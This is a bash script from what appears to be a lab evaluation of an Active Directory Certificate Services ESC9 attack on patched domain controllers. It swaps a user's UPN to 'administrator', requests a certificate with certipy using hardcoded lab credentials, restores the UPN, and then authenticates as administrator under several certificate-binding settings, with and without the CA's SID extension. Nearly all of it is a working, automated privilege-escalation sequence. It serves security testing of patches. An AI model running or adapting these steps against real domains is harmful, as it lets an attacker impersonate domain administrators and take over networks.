#!/usr/bin/env bash
# Item 72 (ESC9 half): the real UPN swap on a patched pair.
#  A. ESC9-NoSecExt with its 0x80000 flag intact: swap alice's UPN to
#     administrator, enrol, restore the UPN. No SID extension by design.
#  B. The same with 0x80000 cleared, so the CA writes alice's SID extension.
set -uo pipefail
BR="${BR:-patched-3932}"
. "$(dirname "$0")/lib.sh"
OUT="$EVID/72a-$BR"; mkdir -p "$OUT"; cd "$LAB"
guard_branch "$BR"
r3_push_ps
push "$DC01_NAME" r3/ps/r3-22-dc-upn.ps1
push "$DC01_NAME" r3/ps/r3-23-dc-template-flag.ps1
: > "$OUT/run.log"

upn() { local a="$1" t="$2"; gc "$DC01_NAME" 120000 -Command "& 'C:\lab\r3-22-dc-upn.ps1' -Action '$a' -User alice -Upn 'administrator@lab.local' -Tag '$t'" | tail -4; pull "$DC01_NAME" "C:\\lab\\export\\r3-upn-$t.txt" "$OUT/upn-$t.txt"; }
tplflag() { local a="$1" t="$2"; gc "$DC01_NAME" 120000 -Command "& 'C:\lab\r3-23-dc-template-flag.ps1' -Template ESC9-NoSecExt -Action '$a' -Tag '$t'" | tail -4; pull "$DC01_NAME" "C:\\lab\\export\\r3-tplflag-$t.txt" "$OUT/tplflag-$t.txt"; }
restart_certsrv() { gc "$CA01_NAME" 180000 -Command "Restart-Service CertSvc -Force; Start-Sleep 8; (Get-Service CertSvc).Status" | tail -2; }
req_alice() { local out="$1" tpl="$2"; kali "rm -f $out.pfx $out.pem $out.der; timeout 180 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template $tpl -out $out > $out-req.txt 2>&1; echo RC=\$? >> $out-req.txt"; }
wait_warm() { local d=$(( $(date +%s) + 2400 )) i=0
  while [ "$(date +%s)" -lt "$d" ]; do i=$((i+1))
    kali "rm -f wtest.pfx; timeout 120 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template User -out wtest > wtest-req.txt 2>&1; echo RC=\$? >> wtest-req.txt"
    if kali "grep -q 'Successfully requested certificate' wtest-req.txt" >/dev/null 2>&1; then log "CA warm at $i"; return 0; fi
    log "CA cold at $i"; sleep 60; done; return 1; }
req_ok() { local out="$1" tpl="$2" i; for i in 1 2 3 4 5; do req_alice "$out" "$tpl"; kali "grep -q 'Successfully requested certificate' $out-req.txt" >/dev/null 2>&1 && return 0; log "  $out req retry $i"; sleep 75; done; return 1; }
ratchet() { # request until the SID extension state matches <want> (present|absent)
    local out="$1" want="$2" i
    for i in 1 2 3 4; do
        req_ok "$out" ESC9-NoSecExt
        cert_inspect "$out"
        local got=$(kali_raw "grep -o 'SID_EXT=[A-Z]*' /tmp/r3/$BR/$out-carrier.txt | cut -d= -f2")
        log "  $out SID_EXT=$got (want $want)"
        [ "$got" = "$want" ] && return 0
        restart_certsrv >/dev/null; sleep 60
    done
    return 1
}

log "A: flag intact (0x80000 on), UPN swap"
wait_warm || log "  warm wait failed"
tplflag show 72a-before
upn set 72a-set | tee -a "$OUT/run.log"
req_ok esc9swap ESC9-NoSecExt
upn restore 72a-restore | tee -a "$OUT/run.log"
cert_inspect esc9swap; kali "cat esc9swap-carrier.txt" | tee -a "$OUT/run.log"
for scbe in 0 1 2; do
    set_dc "$scbe" '' "72a-A-$scbe" | tail -3
    auth_pfx esc9swap.pfx "esc9swap-admin-$scbe" -username administrator -domain lab.local
done
if [ "$BR" = "patched-2762" ]; then
    log "A2: 2762 true default (both deleted)"
    set_dc absent absent 72a-A-default | tail -3
    auth_pfx esc9swap.pfx esc9swap-admin-default -username administrator -domain lab.local
fi

log "B: clear 0x80000 so the CA adds the SID extension, UPN swap"
tplflag clear-nosecext 72a-clear | tee -a "$OUT/run.log"
restart_certsrv
ratchet esc9clear present
upn set 72a-set-b | tee -a "$OUT/run.log"
ratchet esc9clear present
upn restore 72a-restore-b | tee -a "$OUT/run.log"
for scbe in 0 1 2; do
    set_dc "$scbe" '' "72a-B-$scbe" | tail -3
    auth_pfx esc9clear.pfx "esc9clear-admin-$scbe" -username administrator -domain lab.local
done

log "restore the template flag"
tplflag set-nosecext 72a-refix | tee -a "$OUT/run.log"
restart_certsrv
set_dc 2 0x18 "72a-restore" >/dev/null 2>&1

pull_kali_dir "/tmp/r3/$BR" "$OUT/kali"
{
  echo "item72a ESC9 UPN swap, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  echo "--- template flag ---"; grep -aE 'enroll_flag' "$OUT/tplflag-72a-before.txt" "$OUT/tplflag-72a-clear.txt" "$OUT/tplflag-72a-refix.txt" 2>/dev/null
  echo "--- UPN changes ---"; grep -aE 'upn_' "$OUT/upn-72a-set.txt" "$OUT/upn-72a-restore.txt" "$OUT/upn-72a-set-b.txt" "$OUT/upn-72a-restore-b.txt" 2>/dev/null
  echo "--- carriers ---"; echo "[esc9swap]"; cat "$OUT/kali/esc9swap-carrier.txt" 2>/dev/null; echo "[esc9clear]"; cat "$OUT/kali/esc9clear-carrier.txt" 2>/dev/null
  echo "--- auths A (flag on) ---"; for s in 0 1 2 default; do echo "[SCBE=$s]"; summary_auth "$OUT/kali/esc9swap-admin-$s.txt"; done
  echo "--- auths B (flag cleared, SID ext) ---"; for s in 0 1 2; do echo "[SCBE=$s]"; summary_auth "$OUT/kali/esc9clear-admin-$s.txt"; done
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"
echo "RESULT: ITEM72A_DONE"
